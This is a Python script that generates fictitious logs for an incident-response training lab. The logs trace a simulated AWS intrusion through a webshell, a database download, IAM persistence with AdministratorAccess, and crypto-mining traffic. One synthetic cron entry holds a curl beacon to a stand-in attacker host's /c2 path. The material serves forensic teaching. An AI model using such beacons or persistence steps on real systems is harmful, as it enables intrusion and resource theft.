#!/usr/bin/env python3
# =============================================================================
# gerar-logs.py — Gerador de logs FICTÍCIOS para o laboratório (caso INC-001)
# -----------------------------------------------------------------------------
# Produz logs correlacionados e internamente consistentes:
#   - CloudTrail (JSON)      -> ações na conta AWS (incl. persistência IAM)
#   - VPC Flow Logs (texto)  -> tráfego de rede (incl. beacon de C2 e minerador)
#   - Apache access.log      -> requisições web (incl. exploração da webshell)
#   - auth.log / syslog      -> atividade no SO (cron do minerador, sudo)
#   - GuardDuty (JSON)       -> findings de detecção
#
# Os eventos maliciosos são MISTURADOS a tráfego normal para o aluno precisar
# investigar. Tudo é texto fictício (sem código funcional). Sem dependências.
#
# Uso:   python3 gerar-logs.py [--seed N] [--noise N] [--out DIR]
# =============================================================================

import argparse
import json
import random
import uuid
from datetime import datetime, timedelta, timezone

# --------------------------- IOCs do caso (consistentes) ---------------------
ACCOUNT_ID   = "123456789012"
REGION       = "sa-east-1"
VICTIM_ID    = "i-0abc123def4567890"
ENI_ID       = "eni-0fedcba987654321"
VICTIM_IP    = "10.0.1.50"                 # IP privado da vítima
ATTACKER_IP  = "203.0.113.10"              # exploração + criação de IAM (RFC5737)
POOL_IP      = "198.51.100.23"             # pool de mineração (RFC5737)
IAM_USER     = "svc-backup-prod"           # persistência criada pelo atacante
WEBSHELL     = "/uploads/wp-conf.php"
# Momento do incidente (UTC) — bate com os artefatos plantados na vítima
INCIDENT     = datetime(2025, 11, 18, 3, 10, 0, tzinfo=timezone.utc)

# Atores/IPs legítimos para o "ruído"
LEGIT_USERS  = ["maria.devops", "joao.admin", "ci-deploy-role", "backup-role"]
OFFICE_IPS   = ["177.12.30.4", "177.12.30.5", "189.45.10.20"]  # IPs "da empresa"
NORMAL_VISITORS = ["66.249.66.1", "157.55.39.2", "200.150.10.11",
                   "200.150.10.12", "189.6.44.30", "152.250.8.7"]

UA_NORMAL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/121.0",
]
NORMAL_PATHS = ["/", "/index.html", "/produtos", "/carrinho", "/static/app.css",
                "/static/app.js", "/favicon.ico", "/api/pedidos"]


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def epoch(dt):
    return int(dt.timestamp())


# --------------------------- CloudTrail --------------------------------------
def gen_cloudtrail(noise, rnd):
    records = []

    def record(dt, source, name, user_type, user_name, src_ip, ua, params=None):
        return {
            "eventVersion": "1.08",
            "userIdentity": {
                "type": user_type,
                "principalId": "AIDA" + uuid.uuid4().hex[:16].upper(),
                "arn": f"arn:aws:iam::{ACCOUNT_ID}:user/{user_name}",
                "accountId": ACCOUNT_ID,
                "userName": user_name,
            },
            "eventTime": iso(dt),
            "eventSource": source,
            "eventName": name,
            "awsRegion": REGION,
            "sourceIPAddress": src_ip,
            "userAgent": ua,
            "requestParameters": params or {},
            "responseElements": None,
            "eventID": str(uuid.uuid4()),
            "eventType": "AwsApiCall",
            "recipientAccountId": ACCOUNT_ID,
        }

    # Ruído: atividade administrativa normal nos dias anteriores
    for _ in range(noise):
        dt = INCIDENT - timedelta(days=rnd.randint(1, 7),
                                  hours=rnd.randint(0, 23),
                                  minutes=rnd.randint(0, 59))
        user = rnd.choice(LEGIT_USERS)
        name = rnd.choice(["DescribeInstances", "ListBuckets", "GetObject",
                           "DescribeVolumes", "AssumeRole", "DescribeSecurityGroups"])
        src = rnd.choice(OFFICE_IPS)
        records.append(record(dt, "ec2.amazonaws.com", name, "IAMUser", user, src,
                              "aws-cli/2.15.0"))

    # --- Sequência MALICIOSA (persistência IAM via API a partir do IP atacante)
    t = INCIDENT + timedelta(minutes=4, seconds=7)            # 03:14:07
    records.append(record(t, "iam.amazonaws.com", "CreateUser", "IAMUser",
                          "maria.devops", ATTACKER_IP, "aws-cli/2.15.0 Python/3.11",
                          {"userName": IAM_USER}))
    records.append(record(t + timedelta(seconds=3), "iam.amazonaws.com",
                          "CreateAccessKey", "IAMUser", "maria.devops", ATTACKER_IP,
                          "aws-cli/2.15.0 Python/3.11", {"userName": IAM_USER}))
    records.append(record(t + timedelta(seconds=9), "iam.amazonaws.com",
                          "AttachUserPolicy", "IAMUser", "maria.devops", ATTACKER_IP,
                          "aws-cli/2.15.0 Python/3.11",
                          {"userName": IAM_USER,
                           "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}))
    # Recon a partir da nova chave, alguns minutos depois
    records.append(record(t + timedelta(minutes=6), "sts.amazonaws.com",
                          "GetCallerIdentity", "IAMUser", IAM_USER, ATTACKER_IP,
                          "aws-cli/2.15.0"))
    records.append(record(t + timedelta(minutes=7), "s3.amazonaws.com",
                          "ListBuckets", "IAMUser", IAM_USER, ATTACKER_IP,
                          "aws-cli/2.15.0"))

    records.sort(key=lambda r: r["eventTime"])
    return {"Records": records}


# --------------------------- VPC Flow Logs -----------------------------------
def gen_flowlogs(noise, rnd):
    lines = ["version account-id interface-id srcaddr dstaddr srcport dstport "
             "protocol packets bytes start end action log-status"]

    def row(src, dst, sport, dport, proto, pkts, byts, dt, action="ACCEPT"):
        s = epoch(dt)
        return (f"2 {ACCOUNT_ID} {ENI_ID} {src} {dst} {sport} {dport} {proto} "
                f"{pkts} {byts} {s} {s+59} {action} OK")

    # Ruído: visitantes normais batendo na porta 80/443 da vítima
    for _ in range(noise * 3):
        dt = INCIDENT - timedelta(days=rnd.randint(0, 6),
                                  hours=rnd.randint(0, 23),
                                  minutes=rnd.randint(0, 59))
        lines.append(row(rnd.choice(NORMAL_VISITORS), VICTIM_IP,
                         rnd.randint(40000, 60000), rnd.choice([80, 443]),
                         6, rnd.randint(5, 40), rnd.randint(400, 4000), dt))

    # --- Tráfego MALICIOSO ----------------------------------------------------
    base = INCIDENT
    # Exploração inbound a partir do atacante (porta 80)
    lines.append(row(ATTACKER_IP, VICTIM_IP, 51022, 80, 6, 120, 90211,
                     base + timedelta(minutes=4, seconds=7)))   # exfil ~90KB
    # Beacon de C2 a cada 5 min (saída da vítima -> atacante:80)
    for i in range(6):
        lines.append(row(VICTIM_IP, ATTACKER_IP, rnd.randint(40000, 60000), 80,
                         6, 4, 240, base + timedelta(minutes=5 + i * 5)))
    # Conexões persistentes do "minerador" -> pool:3333
    for i in range(12):
        lines.append(row(VICTIM_IP, POOL_IP, rnd.randint(40000, 60000), 3333,
                         6, rnd.randint(20, 80), rnd.randint(2000, 8000),
                         base + timedelta(minutes=6 + i * 5)))
    return "\n".join(lines)


# --------------------------- Apache access.log -------------------------------
def gen_apache(noise, rnd):
    lines = []

    def line(ip, dt, method, path, status, size, ua):
        ts = dt.strftime("%d/%b/%Y:%H:%M:%S +0000")
        return f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"'

    for _ in range(noise * 2):
        dt = INCIDENT - timedelta(days=rnd.randint(0, 6),
                                  hours=rnd.randint(0, 23),
                                  minutes=rnd.randint(0, 59),
                                  seconds=rnd.randint(0, 59))
        lines.append(line(rnd.choice(NORMAL_VISITORS), dt, "GET",
                          rnd.choice(NORMAL_PATHS), 200, rnd.randint(200, 8000),
                          rnd.choice(UA_NORMAL)))

    # --- Sequência da exploração ---------------------------------------------
    b = INCIDENT
    seq = [
        (b + timedelta(minutes=1),  "POST", "/upload.php", 200, 18, "python-requests/2.31"),
        (b + timedelta(minutes=2, seconds=55), "GET", WEBSHELL + "?probe=1", 200, 12, "curl/7.81.0"),
        (b + timedelta(minutes=3, seconds=40), "POST", WEBSHELL, 200, 34, "curl/7.81.0"),
        (b + timedelta(minutes=4, seconds=7),  "GET", WEBSHELL + "?dl=db.sql", 200, 90211, "curl/7.81.0"),
    ]
    for dt, m, p, st, sz, ua in seq:
        lines.append(line(ATTACKER_IP, dt, m, p, st, sz, ua))

    # ordena por timestamp aproximado (re-parse simples)
    return "\n".join(lines)


# --------------------------- auth.log ----------------------------------------
def gen_authlog(noise, rnd):
    host = "victim-web"
    lines = []

    def line(dt, msg):
        return dt.strftime("%b %d %H:%M:%S ") + f"{host} {msg}"

    for _ in range(noise):
        dt = INCIDENT - timedelta(days=rnd.randint(0, 6),
                                  hours=rnd.randint(0, 23),
                                  minutes=rnd.randint(0, 59))
        lines.append(line(dt, f"CRON[{rnd.randint(1000,9999)}]: (root) CMD (   cd / "
                              f"&& run-parts --report /etc/cron.hourly)"))

    b = INCIDENT
    lines += [
        line(b + timedelta(minutes=5),
             f"sudo:     root : TTY=unknown ; PWD=/ ; USER=root ; "
             f"COMMAND=/usr/local/bin/.kdevtmpfsi"),
        line(b + timedelta(minutes=5),
             f"systemd[1]: Started System Health Monitor."),
        line(b + timedelta(minutes=10),
             f"CRON[4821]: (root) CMD (/usr/bin/curl -m 3 -s http://{ATTACKER_IP}/c2)"),
        line(b + timedelta(minutes=15),
             f"CRON[5102]: (root) CMD (/usr/bin/curl -m 3 -s http://{ATTACKER_IP}/c2)"),
    ]
    return "\n".join(lines)


# --------------------------- GuardDuty ---------------------------------------
def gen_guardduty():
    base = INCIDENT
    findings = [
        {
            "SchemaVersion": "2.0",
            "AccountId": ACCOUNT_ID,
            "Region": REGION,
            "Type": "CryptoCurrency:EC2/BitcoinTool.B!DNS",
            "Severity": 8.0,
            "Title": "EC2 instance is querying a domain associated with crypto-currency activity.",
            "Description": f"EC2 instance {VICTIM_ID} is communicating with a "
                           f"cryptocurrency mining pool.",
            "Resource": {"ResourceType": "Instance",
                         "InstanceDetails": {"InstanceId": VICTIM_ID}},
            "Service": {"Action": {"NetworkConnectionAction":
                        {"RemoteIpDetails": {"IpAddressV4": POOL_IP},
                         "RemotePortDetails": {"Port": 3333}}}},
            "CreatedAt": iso(base + timedelta(minutes=20)),
        },
        {
            "SchemaVersion": "2.0",
            "AccountId": ACCOUNT_ID,
            "Region": REGION,
            "Type": "UnauthorizedAccess:IAMUser/MaliciousIPCaller.Custom",
            "Severity": 7.0,
            "Title": "API call invoked from a known malicious IP address.",
            "Description": f"User maria.devops invoked CreateUser from {ATTACKER_IP}.",
            "Resource": {"ResourceType": "AccessKey",
                         "AccessKeyDetails": {"UserName": "maria.devops"}},
            "Service": {"Action": {"AwsApiCallAction":
                        {"Api": "CreateUser", "ServiceName": "iam.amazonaws.com",
                         "RemoteIpDetails": {"IpAddressV4": ATTACKER_IP}}}},
            "CreatedAt": iso(base + timedelta(minutes=5)),
        },
    ]
    return {"Findings": findings}


# --------------------------- main --------------------------------------------
def main():
    ap = argparse.ArgumentParser(description="Gera logs fictícios do caso INC-001")
    ap.add_argument("--seed", type=int, default=42)
    ap.add_argument("--noise", type=int, default=80,
                    help="volume de eventos normais (ruído) por fonte")
    ap.add_argument("--out", default="logs-inc-001")
    args = ap.parse_args()

    import os
    os.makedirs(args.out, exist_ok=True)
    rnd = random.Random(args.seed)

    with open(f"{args.out}/cloudtrail.json", "w") as f:
        json.dump(gen_cloudtrail(args.noise, rnd), f, indent=2)
    with open(f"{args.out}/vpc-flow-logs.txt", "w") as f:
        f.write(gen_flowlogs(args.noise, rnd) + "\n")
    with open(f"{args.out}/apache-access.log", "w") as f:
        f.write(gen_apache(args.noise, rnd) + "\n")
    with open(f"{args.out}/auth.log", "w") as f:
        f.write(gen_authlog(args.noise, rnd) + "\n")
    with open(f"{args.out}/guardduty-findings.json", "w") as f:
        json.dump(gen_guardduty(), f, indent=2)

    print(f"Logs gerados em ./{args.out}/")
    print("IOCs do caso:")
    print(f"  IP atacante : {ATTACKER_IP}")
    print(f"  IP pool     : {POOL_IP}")
    print(f"  Usuário IAM : {IAM_USER}")
    print(f"  Webshell    : {WEBSHELL}")
    print(f"  Janela      : {iso(INCIDENT)} (+/- minutos)")


if __name__ == "__main__":
    main()
